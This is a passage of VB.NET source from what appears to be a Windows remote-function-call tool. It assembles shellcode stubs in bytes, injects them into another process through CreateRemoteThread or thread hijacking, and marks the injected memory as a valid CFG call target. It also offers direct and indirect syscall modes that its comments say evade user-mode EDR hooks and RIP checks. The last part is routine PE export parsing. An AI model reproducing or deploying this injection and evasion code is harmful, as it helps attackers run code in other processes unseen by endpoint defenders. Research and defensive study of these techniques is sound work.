        If argCount > 16 Then argCount = 16

        ' Syscall mode replaces "call r11" with either:
        '   direct:   mov r10,rcx ; mov eax,SSN ; syscall
        '   indirect: mov r10,rcx ; mov eax,SSN ; mov r11,gadgetVa ; jmp r11
        ' Direct bypasses ntdll's user-mode Nt* stub entirely.  Indirect goes one
        ' step further: the SYSCALL instruction executes with RIP inside ntdll's
        ' .text (the gadget is a "0F 05 C3" triplet at some Nt* stub's syscall
        ' offset), so RIP-fingerprinting EDRs see nothing anomalous.  Neither
        ' mode defeats kernel telemetry (ETW-Ti, notify routines).
        ' The kernel reads stack args at [rsp+0x28+] (as if a CALL had pushed a
        ' return addr + 32-byte shadow), not [rsp+0x20+] like a fastcall would.
        Dim isSyscall As Boolean = (directSyscallSsn >= 0)
        Dim isIndirect As Boolean = isSyscall AndAlso (indirectSyscallGadget <> 0UL)

        Dim stackArgs As Integer = Math.Max(0, argCount - 4)
        ' Stack-arg base:
        '   fastcall (call r11):        32 — call pushes ret addr, kernel/callee sees args at [rsp+0x28]
        '   direct syscall (no call):   40 — no push happens, kernel reads args at [rsp+0x28] directly
        '   indirect syscall (call r11): 32 — call pushes ret addr before ntdll's syscall, same as fastcall
        Dim stackArgBase As Integer = If(isSyscall AndAlso Not isIndirect, 40, 32)
        Dim rspAdj As Integer = stackArgBase + stackArgs * 8
        ' Alignment target for rspAdj depends on entry RSP alignment:
        '   entryRspMod16Is0=False (normal CALL entry, RSP ≡ 8): PUSH RBP → RSP ≡ 0,
        '     so we need rspAdj mod 16 == 0 to keep RSP ≡ 0 before "call r11".
        '   entryRspMod16Is0=True (hijack path where origRSP mod 16 == 8, so newRSP mod
        '     16 == 0): PUSH RBP → RSP ≡ 8, so we need rspAdj mod 16 == 8 to reach
        '     RSP ≡ 0 before "call r11".
        ' Getting this backwards leaves the stack misaligned by 8 for the entire call
        ' into the target function and everything it transitively calls; any MOVAPS
        ' (aligned SSE store) anywhere down that chain then crashes with a #GP.
        Dim alignTarget As Integer = If(entryRspMod16Is0, 8, 0)
        Dim curMod As Integer = ((rspAdj Mod 16) + 16) Mod 16
        If curMod <> alignTarget Then rspAdj += ((alignTarget - curMod + 16) Mod 16)

        ' Encoding-size stability: rspAdj shifts by ±8 depending on entryRspMod16Is0,
        ' which can cross the imm8/imm32 boundary (127→128) for argCount = 15. To keep
        ' stub length invariant to the flag — callers estimate length up-front and
        ' rebuild later — pick encoding based on the worst-case rspAdj across both flag
        ' values (baseline + 8), not the current one.
        Dim useImm8 As Boolean = ((stackArgBase + stackArgs * 8) + 8) <= 127

        Dim c As New List(Of Byte)()

        ' Prologue.  RBP holds the struct pointer and is saved/restored around the call.
        ' Hijack path (hijackStructAddr≠0): struct address is baked in as "mov rbp, imm64"
        '   so the stub is completely self-contained — no register needs to survive SYSRET
        '   or Win32k's syscall exit, both of which can clobber arbitrary GPRs.
        ' CRT path (hijackStructAddr=0): struct pointer arrives in RCX as the thread's
        '   first argument from CreateRemoteThread, so "mov rbp, rcx" is used.
        Dim isHijack As Boolean = (hijackStructAddr <> 0)
        c.Add(&H55)                                              ' push rbp
        If useImm8 Then
            c.AddRange({&H48, &H83, &HEC, CByte(rspAdj)})       ' sub  rsp, imm8
        Else
            c.Add(&H48) : c.Add(&H81) : c.Add(&HEC)
            c.AddRange(BitConverter.GetBytes(rspAdj))            ' sub  rsp, imm32
        End If
        If isHijack Then
            ' 48 BD [imm64] — MOV RBP, imm64 (MOVABS); 10 bytes total.
            ' When called for stub-length estimation (hijackStructAddr=0 sentinel not used
            ' here — caller uses the real address so length is always the same 10 bytes).
            c.Add(&H48) : c.Add(&HBD)
            c.AddRange(BitConverter.GetBytes(hijackStructAddr))  ' mov  rbp, imm64  (struct addr)
        Else
            c.AddRange({&H48, &H89, &HCD})                      ' mov  rbp, rcx
        End If

        ' Early beacon: first possible write via rbp — confirms push+sub+mov all
        ' executed without faulting.  0x10000001 = "past 3-instruction prologue".
        ' Overwritten by the pre-call beacon (0x20000001) and then by GetLastError.
        c.AddRange({&HC7, &H45, &H18, &H1, &H0, &H0, &H10}) ' mov dword [rbp+0x18],0x10000001

        ' Fastcall path only: load funcAddr into r11 for the eventual "call r11".
        ' Direct-syscall path doesn't need this — the SSN goes into eax and the
        ' kernel dispatches based on that, not on any user-provided pointer.
        If Not isSyscall Then
            If isHijack Then
                ' [rbp+0] needs mod=01/disp8=0: ModRM mod=00 r/m=101 encodes RIP-relative, not [rbp].
                c.AddRange({&H4C, &H8B, &H5D, &H0})                ' mov  r11, [rbp+0]  (funcAddr)
            Else
                c.AddRange({&H4C, &H8B, &H19})                     ' mov  r11, [rcx]    (funcAddr)
            End If
        End If

        ' Stack args (args start at struct+0x40 = 64 in the fastcall struct).  Both
        ' paths use rbp as the source base.  Destination differs by mode:
        '   fastcall: dstOff = 32 + (i-4)*8  → arg 5 lands at [rsp+0x28] AFTER "call r11".
        '   syscall : dstOff = 40 + (i-4)*8  → arg 5 lands at [rsp+0x28] AT the syscall
        '             instruction (kernel reads user stack at that offset).
        For i As Integer = 4 To argCount - 1
            Dim srcOff As Integer = 32 + i * 8
            Dim dstOff As Integer = stackArgBase + (i - 4) * 8
            If srcOff <= 127 Then
                c.AddRange({&H48, &H8B, &H45, CByte(srcOff)})   ' mov rax,[rbp+srcOff]
            Else
                c.Add(&H48) : c.Add(&H8B) : c.Add(&H85)
                c.AddRange(BitConverter.GetBytes(srcOff))        ' mov rax,[rbp+srcOff32]
            End If
            If dstOff <= 127 Then
                c.AddRange({&H48, &H89, &H44, &H24, CByte(dstOff)}) ' mov [rsp+dstOff],rax
            Else
                c.Add(&H48) : c.Add(&H89) : c.Add(&H84) : c.Add(&H24)
                c.AddRange(BitConverter.GetBytes(dstOff))
            End If
        Next

        ' Register args.  Hijack path uses [rbp+off]; CRT path uses [rcx+off] and
        ' loads rcx last (clobbering the struct-ptr base only after all reads are done).
        If isHijack Then
            If argCount >= 3 Then c.AddRange({&H4C, &H8B, &H45, &H30})  ' mov r8, [rbp+0x30]
            If argCount >= 4 Then c.AddRange({&H4C, &H8B, &H4D, &H38})  ' mov r9, [rbp+0x38]
            If argCount >= 1 Then c.AddRange({&H48, &H8B, &H4D, &H20})  ' mov rcx,[rbp+0x20]
            If argCount >= 2 Then c.AddRange({&H48, &H8B, &H55, &H28})  ' mov rdx,[rbp+0x28]
        Else
            If argCount >= 2 Then c.AddRange({&H48, &H8B, &H51, &H28})  ' mov rdx,[rcx+0x28]
            If argCount >= 3 Then c.AddRange({&H4C, &H8B, &H41, &H30})  ' mov r8, [rcx+0x30]
            If argCount >= 4 Then c.AddRange({&H4C, &H8B, &H49, &H38})  ' mov r9, [rcx+0x38]
            If argCount >= 1 Then c.AddRange({&H48, &H8B, &H49, &H20})  ' mov rcx,[rcx+0x20]
        End If

        If Not isSyscall Then
            ' Mirror GPRs to XMM0-3 for float/double ABI.  Nt syscalls never take
            ' floats/doubles — the kernel doesn't look at XMM regs — so skip.
            If argCount >= 1 Then c.AddRange({&H66, &H48, &HF, &H6E, &HC1})  ' movq xmm0,rcx
            If argCount >= 2 Then c.AddRange({&H66, &H48, &HF, &H6E, &HCA})  ' movq xmm1,rdx
            If argCount >= 3 Then c.AddRange({&H66, &H49, &HF, &H6E, &HD0})  ' movq xmm2,r8
            If argCount >= 4 Then c.AddRange({&H66, &H49, &HF, &H6E, &HD9})  ' movq xmm3,r9
        End If

        ' Progress beacon: write 0x20000001 to [rbp+0x18] (lastError slot) just before
        ' call r11 / syscall.  If the process dies with retVal still SENTINEL but
        ' [rbp+0x18] has this value, the crash occurred inside the callee, not in setup.
        c.AddRange({&HC7, &H45, &H18, &H1, &H0, &H0, &H20}) ' mov dword [rbp+0x18],0x20000001

        If isSyscall Then
            ' Canonical syscall prologue is shared between direct and indirect:
            '   4C 8B D1        mov r10, rcx     ; syscall destroys rcx (→user rip)
            '   B8 XX XX XX XX  mov eax, <SSN>
            c.AddRange({&H4C, &H8B, &HD1})
            c.Add(&HB8)
            c.AddRange(BitConverter.GetBytes(directSyscallSsn))

            If isIndirect Then
                ' Indirect dispatch: CALL a "0F 05 C3" (syscall; ret) gadget
                ' inside ntdll's .text.  We can't JMP here — there's no ret
                ' address on our stack for ntdll's C3 to pop, so JMP would
                ' send execution to garbage.  CALL pushes our resume address,
                ' the C3 pops it, and we continue with the epilogue below.
                '   49 BB YY..YY(8)  mov r11, gadgetVa
                '   41 FF D3         call r11
                c.Add(&H49) : c.Add(&HBB)
                c.AddRange(BitConverter.GetBytes(indirectSyscallGadget))
                c.AddRange({&H41, &HFF, &HD3})
                ' NTSTATUS in RAX → retVal slot, same as direct.
                c.AddRange({&H48, &H89, &H45, &H10})                ' mov [rbp+0x10],rax
            Else
                ' Direct: emit the 0F 05 inline.
                c.AddRange({&HF, &H5})
                ' NTSTATUS in RAX → retVal slot.  rbp is preserved by the syscall
                ' convention so [rbp+0x10] is still addressable.
                c.AddRange({&H48, &H89, &H45, &H10})                ' mov [rbp+0x10],rax
                ' Skip the GLE block entirely — Nt* returns NTSTATUS in RAX and never
                ' touches TEB->LastErrorValue.  [rbp+0x18] stays at the 0x20000001
                ' pre-call beacon, which is a fine "no LastError captured" signal.
            End If
        Else
            ' Call + store retVal at struct[+0x10] via rbp (not r10)
            c.AddRange({&H41, &HFF, &HD3})                           ' call r11
            c.AddRange({&H48, &H89, &H45, &H10})                    ' mov [rbp+0x10],rax

            ' Conditional GetLastError via rbp:
            '   mov r11,[rbp+0x08]  ; gleAddr
            '   test r11,r11
            '   jz +7               ; skip call+mov (7 bytes)
            '   call r11            (3 bytes)
            '   mov [rbp+0x18],rax  (4 bytes)
            c.AddRange({&H4C, &H8B, &H5D, &H8})                     ' mov r11,[rbp+0x08]
            c.AddRange({&H4D, &H85, &HDB})                           ' test r11,r11
            c.AddRange({&H74, &H7})                                  ' jz +7
            c.AddRange({&H41, &HFF, &HD3})                           ' call r11
            c.AddRange({&H48, &H89, &H45, &H18})                    ' mov [rbp+0x18],rax
        End If

        ' Epilogue
        If useImm8 Then
            c.AddRange({&H48, &H83, &HC4, CByte(rspAdj)})
        Else
            c.Add(&H48) : c.Add(&H81) : c.Add(&HC4)
            c.AddRange(BitConverter.GetBytes(rspAdj))
        End If
        c.Add(&H5D)  ' pop rbp  (restores caller's rbp from stack)
        c.Add(&HC3)  ' ret

        Return c.ToArray()
    End Function

    '===========================================================================
    ' x86 multi-arg shellcode stub for 32-bit (WOW64) target processes.
    '
    ' Param struct layout at [ESI]:
    '   [+00] funcAddr   DWORD  -> function to call
    '   [+04] gleAddr    DWORD  -> GetLastError addr (0 = skip)
    '   [+08] retVal     DWORD  written by stub after call
    '   [+0C] lastError  DWORD  written by stub: EAX from GetLastError
    '                                             (or beacon value if gleAddr=0)
    '   [+10] arg[0]     DWORD  -> pushed / ECX for fastcall
    '   [+14] arg[1]     DWORD  -> pushed / EDX for fastcall
    '   [+18] arg[2]     DWORD  -> pushed  ...
    '
    ' Supported calling conventions:
    '   Stdcall  — callee cleans args (Win32 default).  ret 4 at end.
    '   Cdecl    — caller cleans args (all CRT functions).
    '              Stub emits ADD ESP, argCount*4 after the call so the stack
    '              is balanced before GetLastError and the epilogue.
    '   Fastcall — first two args in ECX/EDX; remainder pushed right-to-left;
    '              callee cleans all.  ret 4 at end.
    '===========================================================================
    ' hijackStructAddr: when non-zero the struct pointer is baked into the stub as an
    ' absolute imm32 ("mov esi, imm32") so the stub is completely self-contained — no
    ' caller-pushed param DWORD is required, matching the x64 stub's hijack path.
    ' Pass 0 (default) for the CreateRemoteThread path where the struct pointer arrives
    ' on the stack at [EBP+8] as the thread's first argument.  The epilogue is also
    ' adjusted: hijack path ends with plain "ret" (no param to clean up); CRT path ends
    ' with "ret 4" to strip the structPtr DWORD that CreateRemoteThread pushed (the
    ' stub itself is always __stdcall to Windows regardless of the target function's
    ' calling convention).
    '===========================================================================
    Private Function BuildCallStub32(argCount As Integer,
                                     Optional cc As CallingConvention32 = CallingConvention32.Stdcall,
                                     Optional hijackStructAddr As UInteger = 0UI) As Byte()
        If argCount < 0 Then argCount = 0
        If argCount > 16 Then argCount = 16

        Dim isHijack As Boolean = (hijackStructAddr <> 0UI)
        Dim c As New List(Of Byte)()

        ' Prologue — establish stack frame and save ESI (callee-saved).
        ' Frame is kept even in hijack mode so the stub's own push/pop pairs stay
        ' balanced and the original EBP/ESI values are preserved for whatever
        ' the hijacked thread was doing before its EIP was redirected here.
        c.Add(&H55)                         ' push ebp
        c.AddRange({&H89, &HE5})            ' mov  ebp, esp
        c.Add(&H56)                         ' push esi

        ' Load structPtr into ESI.
        ' Hijack path (hijackStructAddr≠0): struct address is baked in as
        '   "mov esi, imm32" so the stub is completely self-contained and can
        '   be entered from a hijacked EIP without a fake stack arg being set up.
        ' CRT path (hijackStructAddr=0): struct pointer arrives on the stack at
        '   [EBP+8] as the thread's first argument from CreateRemoteThread.
        If isHijack Then
            c.Add(&HBE)                                              ' mov  esi, imm32
            c.AddRange(BitConverter.GetBytes(hijackStructAddr))      ' (struct addr)
        Else
            c.AddRange({&H8B, &H75, &H8})                            ' mov  esi, [ebp+8]
        End If

        ' Early beacon: first possible write via ESI — confirms push+mov+push
        ' and the ESI load all executed without faulting.  0x10000001 = "past
        ' prologue".  Overwritten by the pre-call beacon (0x20000001) and
        ' then by GetLastError (or left at 0x20000001 if gleAddr=0).
        c.AddRange({&HC7, &H46, &HC, &H1, &H0, &H0, &H10}) ' mov dword [esi+0xC],0x10000001

        Select Case cc
            Case CallingConvention32.Fastcall
                ' __fastcall: ECX = arg[0], EDX = arg[1], rest pushed right-to-left
                ' Push stack args first (right-to-left)
                For i As Integer = argCount - 1 To 2 Step -1
                    Dim off As Integer = 16 + i * 4
                    If off <= 127 Then
                        c.AddRange({&HFF, &H76, CByte(off)})        ' push dword [esi+off]
                    Else
                        c.Add(&HFF) : c.Add(&HB6)
                        c.AddRange(BitConverter.GetBytes(off))
                    End If
                Next
                ' Load ECX = arg[0], EDX = arg[1]
                If argCount >= 1 Then c.AddRange({&H8B, &H4E, &H10})  ' mov ecx, [esi+0x10]
                If argCount >= 2 Then c.AddRange({&H8B, &H56, &H14})  ' mov edx, [esi+0x14]

            Case Else  ' Stdcall and Cdecl: push all args right-to-left
                For i As Integer = argCount - 1 To 0 Step -1
                    Dim off As Integer = 16 + i * 4
                    If off <= 127 Then
                        c.AddRange({&HFF, &H76, CByte(off)})        ' push dword [esi+off]
                    Else
                        c.Add(&HFF) : c.Add(&HB6)
                        c.AddRange(BitConverter.GetBytes(off))
                    End If
                Next
        End Select

        ' Progress beacon: write 0x20000001 to [esi+0xC] (lastError slot) just
        ' before the call.  If the process dies with retVal still SENTINEL but
        ' [esi+0xC] holds this value, the crash occurred inside the callee
        ' (not during stub setup).  ESI is unchanged by pushes so the beacon
        ' still lands in the remote struct, not on the freshly-pushed args.
        c.AddRange({&HC7, &H46, &HC, &H1, &H0, &H0, &H20}) ' mov dword [esi+0xC],0x20000001

        ' Call [ESI+0] — funcAddr
        c.AddRange({&HFF, &H56, &H0})      ' call dword [esi+0]

        ' __cdecl: caller must clean the args it pushed from the stack.
        ' Emit ADD ESP, argCount*4 to restore ESP before GetLastError and epilogue.
        ' __stdcall/__fastcall: callee already cleaned — no ADD ESP needed.
        If cc = CallingConvention32.Cdecl AndAlso argCount > 0 Then
            Dim cleanBytes As Integer = argCount * 4
            If cleanBytes <= 127 Then
                c.AddRange({&H83, &HC4, CByte(cleanBytes)})          ' add esp, imm8
            Else
                c.Add(&H81) : c.Add(&HC4)
                c.AddRange(BitConverter.GetBytes(cleanBytes))         ' add esp, imm32
            End If
        End If

        ' Save EAX (return value) into retVal at [ESI+8]
        c.AddRange({&H89, &H46, &H8})      ' mov [esi+8], eax

        ' Conditional GetLastError (also used for errno readback — caller passes gleAddr=0
        ' when it wants to skip, e.g. pure CRT functions that set errno not LastError).
        '   mov eax, [esi+4]  ; gleAddr
        '   test eax, eax
        '   jz  +5            ; skip call+mov (FF D0 + 89 46 0C = 5 bytes)
        '   call eax
        '   mov [esi+0C], eax
        c.AddRange({&H8B, &H46, &H4})      ' mov eax, [esi+4]
        c.AddRange({&H85, &HC0})            ' test eax, eax
        c.AddRange({&H74, &H5})            ' jz +5
        c.AddRange({&HFF, &HD0})            ' call eax
        c.AddRange({&H89, &H46, &HC})      ' mov [esi+0C], eax

        ' Epilogue — restore callee-saved ESI and frame.
        ' Hijack path: plain "ret" — no param DWORD to strip (stub was entered
        '   by a hijacked EIP, not via a Win32 thread start with structPtr on
        '   the stack).  The caller of the hijack setup is expected to have
        '   arranged the stack so this ret returns to the original EIP.
        ' CRT path: "ret 4" — strips the structPtr DWORD CreateRemoteThread
        '   pushed (the stub itself is always __stdcall to Windows).
        c.Add(&H5E)                         ' pop esi
        c.Add(&H5D)                         ' pop ebp
        If isHijack Then
            c.Add(&HC3)                     ' ret
        Else
            c.AddRange({&HC2, &H4, &H0})   ' ret 4
        End If

        Return c.ToArray()
    End Function

    ' Dispatch to the appropriate stub builder based on target bitness and calling convention.
    ' directSyscallSsn / indirectSyscallGadget are x64-only for now; Wow64 direct syscall
    ' would require a stolen Wow64Transition call ("Heaven's Gate") that's not implemented.
    Private Function BuildCallStub(argCount As Integer, is32Bit As Boolean,
                                   Optional cc32 As CallingConvention32 = CallingConvention32.Stdcall,
                                   Optional directSyscallSsn As Integer = -1,
                                   Optional indirectSyscallGadget As ULong = 0UL) As Byte()
        If is32Bit Then
            If directSyscallSsn >= 0 Then
                Throw New NotSupportedException("Direct/indirect syscall stub for Wow64 (32-bit) targets is not implemented.")
            End If
            Return BuildCallStub32(argCount, cc32)
        End If
        Return BuildCallStub64(argCount,
                               directSyscallSsn:=directSyscallSsn,
                               indirectSyscallGadget:=indirectSyscallGadget)
    End Function

    Public Function CallRemoteFunctionMultiArg(
                        hProcess As IntPtr,
                        funcAddr As IntPtr,
                        args() As Long,
                        gleAddr As IntPtr,
                        Optional is32Bit As Boolean = False,
                        Optional debugAction As Action(Of String) = Nothing,
                        Optional cancelToken As System.Threading.CancellationToken = Nothing,
                        Optional cc32 As CallingConvention32 = CallingConvention32.Stdcall,
                        Optional errnoAddr As IntPtr = Nothing,
                        Optional directSyscallSsn As Integer = -1,
                        Optional indirectSyscallGadget As ULong = 0UL
                    ) As RemoteCallResult

        Dim result As New RemoteCallResult()

        ' On a 64-bit host, IntPtr.Size = 8.  A 32-bit host cannot inject into
        ' 64-bit targets anyway, so we only need to guard against the mismatch
        ' where the host is 64-bit but the target is 32-bit (WOW64), which is
        ' now handled correctly by the x86 stub path.
        If IntPtr.Size <> 8 AndAlso Not is32Bit Then
            AppUtils.DebugLog("RemoteCall", "32-bit host can only call 32-bit targets.", debugAction)
            Return result
        End If

        ' Slot size in the param struct and bytes read back depend on bitness.
        Dim slotSize As Integer = If(is32Bit, 4, 8)
        Dim headerSize As Integer = slotSize * 4   ' funcAddr + gleAddr + retVal + lastError

        Dim argCount As Integer = If(args IsNot Nothing, Math.Min(args.Length, 16), 0)
        Dim stub() As Byte = BuildCallStub(argCount, is32Bit, cc32, directSyscallSsn, indirectSyscallGadget)
        Dim structSize As Integer = headerSize + argCount * slotSize
        Dim stubLen As Integer = stub.Length
        Dim structOff As Integer = ((stubLen + 15) \ 16) * 16
        Dim totalSize As Integer = structOff + structSize

        Dim blob(totalSize - 1) As Byte
        System.Buffer.BlockCopy(stub, 0, blob, 0, stubLen)

        If is32Bit Then
            ' x86 struct: all fields are DWORDs
            Dim fAddr32 As Integer = CInt(funcAddr.ToInt64() And &HFFFFFFFFL)
            Dim gAddr32 As Integer = CInt(gleAddr.ToInt64() And &HFFFFFFFFL)
            System.Buffer.BlockCopy(BitConverter.GetBytes(fAddr32), 0, blob, structOff, 4)
            System.Buffer.BlockCopy(BitConverter.GetBytes(gAddr32), 0, blob, structOff + 4, 4)
            For i As Integer = 0 To argCount - 1
                Dim arg32 As Integer = CInt(args(i) And &HFFFFFFFFL)
                System.Buffer.BlockCopy(BitConverter.GetBytes(arg32), 0, blob, structOff + headerSize + i * 4, 4)
            Next
        Else
            ' x64 struct: all fields are QWORDs
            System.Buffer.BlockCopy(BitConverter.GetBytes(funcAddr.ToInt64()), 0, blob, structOff, 8)
            System.Buffer.BlockCopy(BitConverter.GetBytes(gleAddr.ToInt64()), 0, blob, structOff + 8, 8)
            For i As Integer = 0 To argCount - 1
                System.Buffer.BlockCopy(BitConverter.GetBytes(args(i)), 0, blob, structOff + 32 + i * 8, 8)
            Next
        End If

        Dim remoteBlob As IntPtr = AllocRemoteExecutableMemory(hProcess, CUInt(totalSize))
        If remoteBlob = IntPtr.Zero Then
            AppUtils.DebugLog("RemoteCall", "VirtualAllocEx failed for shellcode.", debugAction)
            Return result
        End If

        Dim hThread As IntPtr = IntPtr.Zero
        Try
            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteBlob, blob, CUInt(totalSize), written) Then
                Throw New Exception($"WriteProcessMemory failed: {Marshal.GetLastWin32Error()}")
            End If

            Dim structAddr As New IntPtr(remoteBlob.ToInt64() + structOff)
            AppUtils.DebugLog("RemoteCall", $"  Stub@0x{remoteBlob.ToInt64():X}  struct@0x{structAddr.ToInt64():X}  args={argCount}  is32={is32Bit}  cc={cc32}", debugAction)

            ' CFG-enabled processes require the thread start address to be a registered
            ' valid call target.  The shellcode blob is dynamically allocated private
            ' memory — it is never in any DLL's guard table — so RtlUserThreadStart's
            ' CFG-checked indirect call would __fastfail before the first byte executes.
            ' Register offset 0 of the blob as valid so the thread can start.
            If IsProcessCfgEnabled(hProcess) Then
                Dim cfgEntry As IntPtr = Marshal.AllocHGlobal(16)
                Try
                    Marshal.WriteInt64(cfgEntry, 0L)
                    Marshal.WriteInt64(New IntPtr(cfgEntry.ToInt64() + 8L), 1L)  ' CFG_CALL_TARGET_VALID
                    Dim cfgOk = SetProcessValidCallTargets(hProcess, remoteBlob, New UIntPtr(CUInt(totalSize)), 1UI, cfgEntry)
                    AppUtils.DebugLog("RemoteCall", $"  CFG: shellcode blob @ 0x{remoteBlob.ToInt64():X} registered as valid call target: {If(cfgOk, "✓", $"FAILED err={Marshal.GetLastWin32Error()}")}", debugAction)
                Finally
                    Marshal.FreeHGlobal(cfgEntry)
                End Try
            End If

            Dim threadId As UInteger = 0UI
            hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0UI, remoteBlob, structAddr, 0UI, threadId)
            If hThread = IntPtr.Zero Then
                Throw New Exception($"CreateRemoteThread failed: {Marshal.GetLastWin32Error()}")
            End If

            Const POLL_MS As UInteger = 250UI
            Dim sw = Stopwatch.StartNew()
            Do
                If cancelToken.IsCancellationRequested Then
                    result.Cancelled = True
                    AppUtils.DebugLog("  Call cancelled — terminating remote thread.", debugAction)
                    TerminateThread(hThread, 1UI)
                    Return result
                End If
                Dim wr = WaitForSingleObject(hThread, POLL_MS)
                If wr <> &H102UI Then Exit Do
                If sw.Elapsed.TotalSeconds >= 30.0 Then
                    result.TimedOut = True
                    ' CRITICAL: the remote thread is still running at this point — it has
                    ' not signalled, it simply hasn't finished within the poll window. The
                    ' Finally block below unconditionally calls VirtualFreeEx on remoteBlob,
                    ' which holds the shellcode AND the param struct the thread is reading
                    ' from. Falling through without stopping the thread first means a still-
                    ' executing remote thread can have its code/stack memory unmapped out
                    ' from under it, which reliably crashes (or worse, silently corrupts)
                    ' the target process. Terminate it first, exactly as the cancellation
                    ' branch above already does, so the memory is only freed once nothing
                    ' is executing inside it.
                    AppUtils.DebugLog("  WARNING: Remote call timed out (30 s) — terminating remote thread before freeing shellcode memory.", debugAction)
                    TerminateThread(hThread, 1UI)
                    Exit Do
                End If
            Loop

            ' Read back retVal and lastError.  Offsets and sizes differ by bitness.
            If is32Bit Then
                ' x86: retVal @ +8 (DWORD), lastError @ +12 (DWORD)
                ' Use ToUInt32 (not ToInt32) then zero-extend to Long so that
                ' 32-bit addresses with bit 31 set (e.g. above 2 GB in a LAA/WOW64
                ' process) are not sign-extended into negative 64-bit values.
                Dim retBytes(3) As Byte
                Dim read As Integer = 0
                Rpm(hProcess, New IntPtr(structAddr.ToInt64() + 8), retBytes, 4, read)
                result.ReturnValue = CLng(BitConverter.ToUInt32(retBytes, 0))
                Rpm(hProcess, New IntPtr(structAddr.ToInt64() + 12), retBytes, 4, read)
                result.LastError = CLng(BitConverter.ToUInt32(retBytes, 0))
            Else
                ' x64: retVal @ +16 (QWORD), lastError @ +24 (QWORD)
                Dim retBytes(7) As Byte
                Dim read As Integer = 0
                Rpm(hProcess, New IntPtr(structAddr.ToInt64() + 16), retBytes, 8, read)
                result.ReturnValue = BitConverter.ToInt64(retBytes, 0)
                Rpm(hProcess, New IntPtr(structAddr.ToInt64() + 24), retBytes, 8, read)
                result.LastError = BitConverter.ToInt64(retBytes, 0)
            End If

            ' Read CRT errno if the caller provided the address of the _errno() result.
            ' _errno() returns int* so we read 4 bytes from errnoAddr.
            If errnoAddr <> IntPtr.Zero Then
                Dim errnoBytes(3) As Byte
                Dim read As Integer = 0
                If Rpm(hProcess, errnoAddr, errnoBytes, 4, read) AndAlso read = 4 Then
                    result.ErrnoValue = BitConverter.ToInt32(errnoBytes, 0)
                End If
            End If

            result.Succeeded = Not result.TimedOut AndAlso Not result.Cancelled

            ' ── Suspect-null-output heuristic ────────────────────────────────
            ' If the call returned STATUS_SUCCESS (0) but every argument slot in
            ' the param struct still reads back as zero, the callee almost
            ' certainly wrote its output to a wrong address.  The most common
            ' cause: the caller stored a *local* IntPtr value (e.g. a .NET heap
            ' address) as the argument instead of the *remote* VirtualAllocEx
            ' address of the output buffer.
            If result.Succeeded AndAlso result.ReturnValue = 0 AndAlso argCount > 0 Then
                Dim allArgSlotsZero As Boolean = True
                For i As Integer = 0 To argCount - 1
                    Dim slotBuf(slotSize - 1) As Byte
                    Dim slotRead As Integer = 0
                    Dim slotAddr As New IntPtr(structAddr.ToInt64() + headerSize + i * slotSize)
                    If Rpm(hProcess, slotAddr, slotBuf, slotSize, slotRead) Then
                        If slotBuf.Any(Function(b) b <> 0) Then
                            allArgSlotsZero = False
                            Exit For
                        End If
                    End If
                Next
                result.SuspectNullOutputs = allArgSlotsZero
            End If

        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            VirtualFreeEx(hProcess, remoteBlob, 0UI, MEM_RELEASE)
        End Try

        Return result
    End Function

    ' ─────────────────────────────────────────────────────────────────────────
    ' PE export enumeration
    ' ─────────────────────────────────────────────────────────────────────────
    ' Reads and returns the named + ordinal-only exports of a DLL on disk as an
    ' array of "FunctionName:0xRVA" or "#ordinal:0xRVA" strings, sorted
    ' alphabetically.  Forwarded exports are detected and logged but are NOT
    ' added to the returned list (they carry no local RVA to call).
    '
    ' Delegates all PE parsing to PeInspector.ParsePe so that section-walking
    ' and RVA-to-file-offset conversion are not duplicated here.
    Public Function GetDllExportedFunctions(dllPath As String,
                                            Optional debugAction As Action(Of String) = Nothing) As String()
        AppUtils.DebugLog("ParseExports", $"Opening: {dllPath}", debugAction)

        Dim pe = PeInspector.ParsePe(dllPath)

        If Not pe.IsValidPe Then
            AppUtils.DebugLog("ParseExports", $"PE parse failed: {pe.ParseError}", debugAction)
            Return Array.Empty(Of String)()
        End If

        AppUtils.DebugLog("ParseExports", $"File size: {pe.FileBytes.Length} bytes", debugAction)
        AppUtils.DebugLog("ParseExports", $"PE magic: 0x{pe.OptionalHeader.Magic:X4} - {If(pe.IsPe32Plus, "64-bit", "32-bit")}", debugAction)
        AppUtils.DebugLog("ParseExports", $"Number of sections: {pe.CoffHeader.NumberOfSections}", debugAction)

        ' Export directory is data directory index 0
        If pe.DataDirectories.Count = 0 OrElse pe.DataDirectories(0).VirtualAddress = 0 OrElse pe.DataDirectories(0).Size = 0 Then
            AppUtils.DebugLog("ParseExports", "No export directory found", debugAction)
            Return Array.Empty(Of String)()
        End If

        ' The export directory VA range is used to detect forwarded exports.
        ' Any function RVA that falls within [exportDirVA, exportDirVA+exportDirSize)
        ' is a forwarded export — the bytes at that offset are an ASCII forward string
        ' like "NTDLL.RtlAllocateHeap", not executable code.
        Dim exportDirVA As UInteger = pe.DataDirectories(0).VirtualAddress
        Dim exportDirSize As UInteger = pe.DataDirectories(0).Size
        Dim exportDirEnd As UInteger = exportDirVA + exportDirSize

        Dim exportDirOffset = pe.RvaToOffset(exportDirVA)
        If exportDirOffset < 0 OrElse exportDirOffset + 40 > pe.FileBytes.Length Then
            AppUtils.DebugLog("ParseExports", "Export directory RVA could not be mapped to file offset", debugAction)
            Return Array.Empty(Of String)()
        End If

        ' Read IMAGE_EXPORT_DIRECTORY (40 bytes) directly from the file byte array.
        ' Full layout:
        '   +0  Characteristics     (4)
        '   +4  TimeDateStamp       (4)
        '   +8  MajorVersion        (2)
        '   +10 MinorVersion        (2)
        '   +12 Name                (4)  <- RVA of the DLL name string
        '   +16 Base                (4)  <- ordinal base
        '   +20 NumberOfFunctions   (4)
        '   +24 NumberOfNames       (4)
        '   +28 AddressOfFunctions  (4)
        '   +32 AddressOfNames      (4)
        '   +36 AddressOfNameOrdinals (4)
        Dim data = pe.FileBytes
        Dim p = exportDirOffset + 16          ' skip to Base field
        Dim ordinalBase As UInteger = BitConverter.ToUInt32(data, p) : p += 4
        Dim numberOfFunctions As UInteger = BitConverter.ToUInt32(data, p) : p += 4
        Dim numberOfNames As UInteger = BitConverter.ToUInt32(data, p) : p += 4
        Dim addressOfFunctions As UInteger = BitConverter.ToUInt32(data, p) : p += 4
        Dim addressOfNames As UInteger = BitConverter.ToUInt32(data, p) : p += 4
        Dim addressOfNameOrdinals As UInteger = BitConverter.ToUInt32(data, p)

